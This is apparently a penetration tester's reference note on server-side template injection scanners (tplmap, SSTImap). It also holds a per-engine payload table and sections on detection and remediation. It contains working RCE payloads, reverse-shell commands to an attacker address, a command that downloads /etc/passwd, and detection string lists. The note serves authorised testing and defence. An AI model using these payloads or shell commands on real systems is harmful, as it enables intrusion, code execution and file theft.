# SSTI Tooling

Automated SSTI tooling collapses the detect → fingerprint → escalate loop into one command, and this note covers the two scanners that matter — the archived `tplmap` and its maintained successor `SSTImap` — plus the per-engine payload quick reference you fall back on when the scanner finds nothing.

> [!warning] Authorised use only
> These tools do not stop at detection: `--os-shell`, `--reverse-shell`, and `--upload` execute code and write files on the target. SSTImap prints its own legal disclaimer on every run — *"Usage of SSTImap for attacking targets without prior mutual consent is illegal."* Run them only against systems you own or have explicit written authorisation to test, and prefer `-S 'id'` over an interactive shell when a single command proves the finding.

---

## Overview

| Tool | Status | Role |
|---|---|---|
| **SSTImap** | Actively maintained; packaged in Kali | Primary scanner. Detection, fingerprinting, template/language/OS shells, file transfer |
| **tplmap** | Archived upstream; the original | Historical reference. Its plugin architecture and CLI shape are what SSTImap inherited |
| **Burp Suite Intruder** | — | Manual probing at scale across many parameters; the right tool when the sink is stored or blind |
| **Burp Collaborator / interactsh** | — | Out-of-band confirmation when nothing is reflected |
| Manual payload lists | — | The quick-reference table below; always the fallback against sandboxed or unusual engines |

> [!note] What is installed here, and what is quoted
> Verified on this host: `command -v sstimap` → `/usr/bin/sstimap` (a shell wrapper for `python3 /usr/share/sstimap/sstimap.py`), Kali package **1.3.3.7-0kali1**, `sstimap -V` → `SSTImap version 1.3.3.7`. **`tplmap` is not installed** — `command -v tplmap` and `command -v tplmap.py` both return nothing, so every tplmap flag below is quoted from the project's documentation and has not been executed here. All SSTImap flags, plugin names, and legend characters below are taken from this machine's real `sstimap -h`, `sstimap --module list`, and source under `/usr/share/sstimap/`.

---

## tplmap — the original

[tplmap](https://github.com/epinna/tplmap) by Emilio Pinna automated detection, engine fingerprinting, and exploitation across most engines. It is the tool most SSTI write-ups reference, and SSTImap's banner still credits it: *"Based on Tplmap"*.

```bash
# Detect + fingerprint on a GET parameter
tplmap.py -u 'https://target/page?name=John'

# POST data / specific parameter
tplmap.py -u 'https://target/page' -d 'name=John' --os-shell

# Inject into a header / cookie
tplmap.py -u 'https://target/' -H 'X-Custom: *'    # * marks injection point

# Drop into an interactive OS shell once exploitable
tplmap.py -u 'https://target/page?name=John' --os-shell

# Upload / download files, reverse shell
tplmap.py -u '...' --upload local.php /var/www/html/s.php
tplmap.py -u '...' --reverse-shell ATTACKER 4444

# Force a specific engine / level
tplmap.py -u '...' -e jinja2 --level 5
```

The project is archived and its payloads no longer track current engine versions. Use SSTImap unless you specifically need tplmap's behaviour for reproducing an old finding.

---

## SSTImap — the maintained successor

`SSTImap` (by `@vladko312`) keeps tplmap's shape and extends it with a crawler, form discovery, an interactive mode, four detection techniques, and a much larger plugin set.

### Target selection

```bash
# Simplest form — SSTImap injects into every query/body/header/cookie parameter it finds
sstimap -u 'https://target.example/page?name=John'

# Interactive mode: pick targets and run modules from a prompt
sstimap -i

# Run detection immediately on entering interactive mode
sstimap -u 'https://target.example/?q=1' -i --run

# Bulk: load URLs or forms from a file, a directory, or STDIN
sstimap --load-urls urls.txt
cat urls.txt | sstimap --load-urls -
sstimap --load-forms forms.json
```

### Request shaping

`-M/--marker` sets the character that pins the injection point (default `*`). `-P/--injection-points` restricts where SSTImap injects when no marker is present — `Q`uery, `B`ody, `H`eaders, `C`ookies; the default is `QBHC`, i.e. everywhere.

```bash
# POST body; -d is stackable
sstimap -u 'https://target.example/greet' -d 'name=John' -d 'lang=en'

# Explicit injection marker — only this position is tested
sstimap -u 'https://target.example/' -H 'X-Forwarded-Host: *'
sstimap -u 'https://target.example/' -C 'session=abc; theme=*'

# Restrict to body parameters only, use PUT, JSON body
sstimap -u 'https://target.example/api/render' -m PUT \
        --data-type json -d '{"template":"*"}' -P B

# Through Burp, with a realistic UA and a delay to stay under rate limits
sstimap -u 'https://target.example/?q=1' -p http://127.0.0.1:8080 \
        --verify-ssl -A --delay 0.5 --log-response
```

`-a/--user-agent` sets a fixed User-Agent; `-A/--random-user-agent` picks one per request from a desktop-browser list. Without either, SSTImap sends its own default — see [Detection](#detection).

### Crawling and form discovery

```bash
# Crawl two levels deep, parse forms, stay on this domain and its subdomains
sstimap -u 'https://target.example/' -c 2 -f --crawl-domains S \
        --crawl-exclude '/logout|/static/' --save-forms forms.json
```

`--empty-forms` treats parameterless pages as GET forms, which surfaces template sinks reached by path or by a default parameter.

### Detection tuning

`-r/--technique` selects among four techniques, default `REBT`:

| Letter | Technique | When it is the only thing that works |
|---|---|---|
| `R` | **Rendered** — the evaluated result appears in the response | Ordinary reflected sinks |
| `E` | **Error-based** — the engine's exception text leaks evaluation | Output is escaped but errors are shown |
| `B` | **Boolean error-based blind** — response differs between a valid and an erroring payload | Nothing reflected, no errors shown |
| `T` | **Time-based blind** — a sleep in the payload delays the response | Stored/async sinks, or a fully silent endpoint |

```bash
# Reflected only — fastest, least noisy
sstimap -u 'https://target.example/?q=1' -r R

# Blind-only run against a silent endpoint, with a longer delay for a noisy network
sstimap -u 'https://target.example/?q=1' -r BT --blind-delay 6 --verify-blind-delay 30

# Deeper escaping levels (1-5, default 1) when the input sits inside quotes/blocks
sstimap -u 'https://target.example/?q=1' -l 5

# Restrict or widen engine coverage
sstimap -u 'https://target.example/?q=1' -e jinja2
sstimap -u 'https://target.example/?q=1' -e python/jinja2,java/freemarker
sstimap -u 'https://target.example/?q=1' -e '*' --legacy --generic
```

`--legacy` re-enables payloads that no longer work against current engine versions (useful against pinned old deployments); `--generic` tries the language-level generic plugins that catch engines with no dedicated module. Both are off by default and both increase request volume substantially.

Boolean-blind detection is profile-driven: `--bool-match` chooses which response attributes are compared (default `code,header_count,cookie_count,byte_len,body_len,body_words,body_lines,encoding,redirects,time,url,content_type,server`), `--bool-match-min` sets how many must be usable (default `7`), `--bool-fuzzy STABLE ERROR` allows small deviations (default `0.05 0.1`), and `--bool-samples COUNT MIN MAX` controls page profiling (default `10 1 7`). On a page with dynamic content — timestamps, CSRF tokens, ad slots — raising `--bool-fuzzy` is usually what makes blind detection work.

### Exploitation

Once a plugin confirms, SSTImap exposes three nested levels of access. Prefer the least invasive that proves the finding.

| Flag | Level | Effect |
|---|---|---|
| `-T`, `--tpl-code` | Template | Inject code in the template engine |
| `-t`, `--tpl-shell` | Template | Interactive shell on the template engine |
| `-X`, `--eval-code` | Host language | Evaluate code in the engine's base language |
| `-x`, `--eval-shell` | Host language | Interactive shell on the base language |
| `-S`, `--os-cmd` | OS | Execute a single operating-system command |
| `-s`, `--os-shell` | OS | Interactive operating-system shell |
| `-B`, `--bind-shell PORT` | OS | Spawn a shell on a TCP port of the target and connect |
| `-R`, `--reverse-shell HOST PORT` | OS | Back-connect a system shell to you |
| `-U`, `--upload LOCAL REMOTE` | Files | Upload a local file (`-F` forces overwrite) |
| `-D`, `--download REMOTE LOCAL` | Files | Download a remote file |

```bash
# Minimal proof — one command, no shell
sstimap -u 'https://target.example/?name=John' -S 'id'

# Prove template-level execution without touching the OS
sstimap -u 'https://target.example/?name=John' -T '{{7*7}}'

# Host-language evaluation (Python/PHP/Ruby/JS depending on the engine)
sstimap -u 'https://target.example/?name=John' -X 'open("/etc/hostname").read()'

# Interactive OS shell; --remote-shell changes the expected shell (default /bin/sh)
sstimap -u 'https://target.example/?name=John' -s --remote-shell /bin/bash

# File transfer
sstimap -u 'https://target.example/?name=John' -D /etc/passwd ./passwd.txt
sstimap -u 'https://target.example/?name=John' -U ./probe.txt /tmp/probe.txt -F

# Reverse shell to your listener
sstimap -u 'https://target.example/?name=John' -R 10.10.14.5 4444
```

### Plugin coverage

`sstimap --module list` prints every plugin; `sstimap --module Jinja2` prints one plugin's language, category, authors, and engine documentation links. Verified output on 1.3.3.7 — legend from the source: **L**egacy, **G**eneric, **U**niversal, **B**ase, **N**o tests, **E**xtra.

| Category | Plugins |
|---|---|
| `languages` | `Java` [BN], `Ruby` [B], `SSI` [LB], `Python` [B], `Php` [B], `Javascript` [B] |
| `php` | `Smarty` [G], `Twig_v1` [L] (≤1.19), `Twig` (≥1.41, ≥2.10, ≥3.0) |
| `generic` | `Python_generic` [U], `Java_EL_generic` [U], `Php_generic` [U], `Javascript_generic` [U], `Eval_generic` [UB] |
| `python` | `Jinja2`, `Tornado` [G], `Mako` [G], `Templite` [L], `Cheetah` [G] |
| `ruby` | `Erb`, `Slim` |
| `javascript` | `Pug` [G], `Dot` [G], `Nunjucks`, `Ejs` [G], `Velocity_js`, `Marko` [G], `Dust` [L] |
| `java` | `SpEL` [G], `Velocity`, `OGNL`, `Freemarker` |

Note the gaps that matter in practice: **there is no Handlebars plugin and no Thymeleaf plugin.** Handlebars needs the prototype-chain chain built by hand ([[SSTI-in-Handlebars]]), and Thymeleaf is only partially covered by `SpEL` and `Java_EL_generic` ([[SSTI-in-Thymeleaf]]). A clean SSTImap run is not evidence of absence.

---

## Per-Engine Payload Quick Reference

The table every scanner run should be checked against by hand — and the one to work from when the target is sandboxed, when the engine has no plugin, or when the sink is stored and no scanner can reach it.

| Engine | Language | Detect | Confirm RCE |
|---|---|---|---|
| Jinja2 | Python | `{{7*7}}`=49, `{{7*'7'}}`=7777777 | `{{cycler.__init__.__globals__.os.popen('id').read()}}` |
| Twig | PHP | `{{7*7}}`=49, `{{7*'7'}}`=49, `{{_self}}` | `{{['id']|filter('system')}}` / `_self.env.registerUndefinedFilterCallback("system")` |
| Freemarker | Java | `${7*7}`=49 | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| Velocity | Java | `#set($x=7*7)$x`=49 | `$e.getClass().forName("java.lang.Runtime")...exec("id")` |
| Smarty | PHP | `{7*7}`=49, `{$smarty.version}` | `{system('id')}` / `{php}system('id');{/php}` |
| ERB | Ruby | `<%= 7*7 %>`=49 | `` <%= `id` %> `` / `<%= system("id") %>` |
| Handlebars | Node | `{{7*7}}` (literal) | constructor/`child_process` prototype chain |
| Thymeleaf | Java/Spring | `${7*7}`, `*{7*7}` | `${T(java.lang.Runtime).getRuntime().exec('id')}` |
| Nunjucks | Node | `{{7*7}}`=49 | `{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}` |

Three corrections worth carrying with the table, each verified locally:

- **Handlebars.** `{{7*7}}` is not "reflected literally" — on handlebars 4.7.9 it raises `Error: Parse error on line 1:` because `*` is illegal in a path expression. Probe with `{{this}}` (`[object Object]`) instead. See [[SSTI-in-Handlebars]].
- **ERB.** `<%= 7*'7' %>` raises `TypeError: String can't be coerced into Integer` on Ruby 3.3.8, while `<%= '7'*7 %>` returns `7777777`. That asymmetry separates Ruby from EJS/JSP, which share the `<% %>` delimiters. See [[SSTI-in-ERB]].
- **Jinja2.** `{{7*'7'}}` → `7777777` and the `cycler` chain both confirmed on Jinja2 3.1.6 in a plain `Environment`; under `SandboxedEnvironment` the same chain renders **empty**, which is a sandbox signal and not an absence of SSTI. See [[SSTI-Sandbox-Escapes]].

---

## Manual tooling

Scanners are weak exactly where SSTI is most valuable: stored sinks, email/PDF renderers, background jobs, and multi-step workflows. Cover those by hand.

**Burp Intruder** across every parameter at once — load the detect column above as a payload list and use Grep-Extract on `49`/`7777777`:

```text
{{7*7}}
{{7*'7'}}
${7*7}
${{7*7}}
#{7*7}
<%= 7*7 %>
{7*7}
*{7*7}
@(7*7)
${{<%[%'"}}%\
```

The last line is PortSwigger's polyglot fuzz string; it is designed to break out of several template and literal contexts at once and provoke an exception, and an engine-named stack trace is a faster fingerprint than any arithmetic result.

**Out-of-band confirmation** for stored and blind sinks — Burp Collaborator or `interactsh-client` as the callback, with the payload planted in a profile field, invoice title, or notification template, then triggered by exercising the feature that renders it. [[Detecting-SSTI]] covers the full probe matrix and [[Blind-SSRF]] covers the OOB infrastructure.

**Payload corpora.** [PayloadsAllTheThings — Server Side Template Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection) is organised per language and stays current; keep the per-engine notes in this folder as the annotated version and PayloadsAllTheThings as the breadth source.

---

## Impact

What running these tools produces — and costs — on an engagement:

| Consequence | Detail |
|---|---|
| Confirmed RCE in one command | `-S 'id'` proves execution without an interactive session, which is usually all a report needs |
| Full filesystem access | `-D`/`-U` read and write as the service account; `-F` overwrites |
| Persistent foothold | `-R`/`-B` establish an interactive shell — treat as a scope decision, not a default |
| High request volume and service disruption | `-e '*' --legacy --generic -l 5` multiplies payloads across every parameter; time-based blind uses real `sleep` calls, and `--verify-blind-delay` defaults to 30 seconds, tying up worker threads |
| Loud, attributable traffic | The default User-Agent identifies the tool and version outright (below) |
| False negatives | No Handlebars or Thymeleaf plugin; sandboxed engines render empty and read as clean |

---

## Detection

**Detecting the tools (defensive).** SSTImap is trivially fingerprintable unless the operator opts out:

- **Default User-Agent.** `/usr/share/sstimap/utils/config.py` sets `"user_agent": f'SSTImap/{version}'`, so an unmodified run sends `User-Agent: SSTImap/1.3.3.7`. Alert on any `SSTImap/` or `tplmap` substring in the UA — there is no benign source for it. Operators who pass `-A`/`--random-user-agent` defeat this, so do not rely on it alone.
- **Payload strings in parameters.** `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `#{7*7}`, `{7*7}`, `*{7*7}`, `@(7*7)`, and the polyglot `${{<%[%'"}}%\`. Log-and-alert rather than block-only: the alert tells you which parameter is being probed.
- **Escalation gadget strings.** `__class__`, `__globals__`, `__subclasses__`, `cycler`, `lipsum`, `freemarker.template.utility.Execute`, `_self.env`, `registerUndefinedFilterCallback`, `T(java.lang.Runtime)`, `child_process`, `mainModule`.
- **Volume and shape.** SSTImap tests every parameter across every plugin at multiple escaping levels. A single client producing hundreds of requests to one endpoint with mutating delimiter characters is the signature, independent of any string match.
- **Time-based blind artefacts.** Clusters of requests whose response times sit near an exact multiple of 4 seconds (the `--blind-delay` default) or 30 seconds (`--verify-blind-delay`) against a normally fast endpoint.
- **Consequences, not probes.** The reliable signals are downstream: the app process spawning `sh`/`bash`/`curl`/`whoami`, outbound DNS with random or host-derived labels, unexpected file writes into web-served directories, and template-engine stack traces appearing in logs. Instrument those and the tool's User-Agent stops mattering.

**Detecting the vulnerability (offensive/assurance).** Run SSTImap in a CI security stage against staging with `-r RE` and `-e '*'` for a fast reflected/error pass, and separately grep the codebase for the sinks — `render_template_string`, `Twig\Environment::createTemplate`, `new Template(...)` from a string, `render inline:`, `Handlebars.compile(<non-literal>)`, `freemarker.template.Configuration.getTemplate` on a user-named path. The static check finds stored sinks the scanner never reaches.

---

## Remediation

Tooling does not fix anything; these are the fixes the tool's findings should drive.

1. **Remove the sink.** Template source must be a static file or fixed literal; user input enters only as bound context data. Every finding in this folder reduces to that one change.
2. **If untrusted templates are a product requirement**, use an engine with no host-language escape hatch (Liquid, lambda-free Mustache) rather than sandboxing a general-purpose engine — see [[SSTI-Sandbox-Escapes]] for why enumerated allow-lists decay.
3. **Configure the strictest available sandbox setting**, not the "safer" one: Freemarker `ALLOWS_NOTHING_RESOLVER`, Velocity `SecureUberspector` on ≥ 2.3, Twig `SecurityPolicy` with no callback-taking filters, Jinja2 `ImmutableSandboxedEnvironment`, Handlebars ≥ 4.7.7 with the prototype guard at its default.
4. **Contain the renderer.** Untrusted templates render in a separate unprivileged process or container with no ambient credentials, a read-only filesystem, denied egress, and a seccomp profile forbidding process creation — this is what makes `--os-shell` fail even when detection succeeds.
5. **Ship the sandbox refusals to your SIEM.** A blocked escape is the highest-quality signal this bug class produces and several engines default to rendering empty and moving on.
6. **Re-test after the fix with the same tool and the same flags**, including `--legacy` and `--generic`, and add the confirmed payload to a regression test so the sink cannot silently return.

---

## References

- [SSTImap](https://github.com/vladko312/SSTImap) — the maintained scanner; version 1.3.3.7 verified installed here from Kali package `1.3.3.7-0kali1`.
- [tplmap](https://github.com/epinna/tplmap) — the original tool by Emilio Pinna, now archived; its flags above are quoted from project documentation and were not executed here.
- [PortSwigger Web Security Academy — Server-side template injection](https://portswigger.net/web-security/server-side-template-injection) — the detect/identify/exploit methodology and the `${{<%[%'"}}%\` polyglot fuzz string.
- [PayloadsAllTheThings — Server Side Template Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection) — per-language payload corpus.
- [OWASP Web Security Testing Guide — Testing for Server-side Template Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/18-Testing_for_Server-side_Template_Injection)
- [PortSwigger — Burp Collaborator](https://portswigger.net/burp/documentation/collaborator) / [interactsh](https://github.com/projectdiscovery/interactsh) — out-of-band confirmation for blind and stored sinks.

---

## Related

- [[Server-Side-Template-Injection(SSTI)]] — the hub note for the class and the engine-selection flow.
- [[Detecting-SSTI]] — the manual probe matrix these tools automate, and the stored/blind cases they miss.
- [[SSTI-Sandbox-Escapes]] — why a clean scan against a sandboxed engine is not a clean bill of health.
- [[SSTI-in-Jinja2]] — the `Jinja2` plugin's payloads, unpacked.
- [[SSTI-in-Twig]] — `Twig` and `Twig_v1` plugin coverage and the version split at 1.19.
- [[SSTI-in-ERB]] — the `Erb` plugin, and the Ruby-vs-EJS disambiguation the table above gets wrong.
- [[SSTI-in-Handlebars]] — no plugin at all; fully manual.
- [[Burp-Suite]] — proxying SSTImap through Burp with `-p http://127.0.0.1:8080`.
- [[Intruder]] — driving the detect-column payload list across many parameters by hand.
- [[Sqlmap]] — the same detect/fingerprint/exploit automation pattern applied to SQL injection.
- [[Blind-SSRF]] — out-of-band callback infrastructure reused for blind SSTI confirmation.
- [[Generic-Payloads]] — the vault's cross-class payload collection.
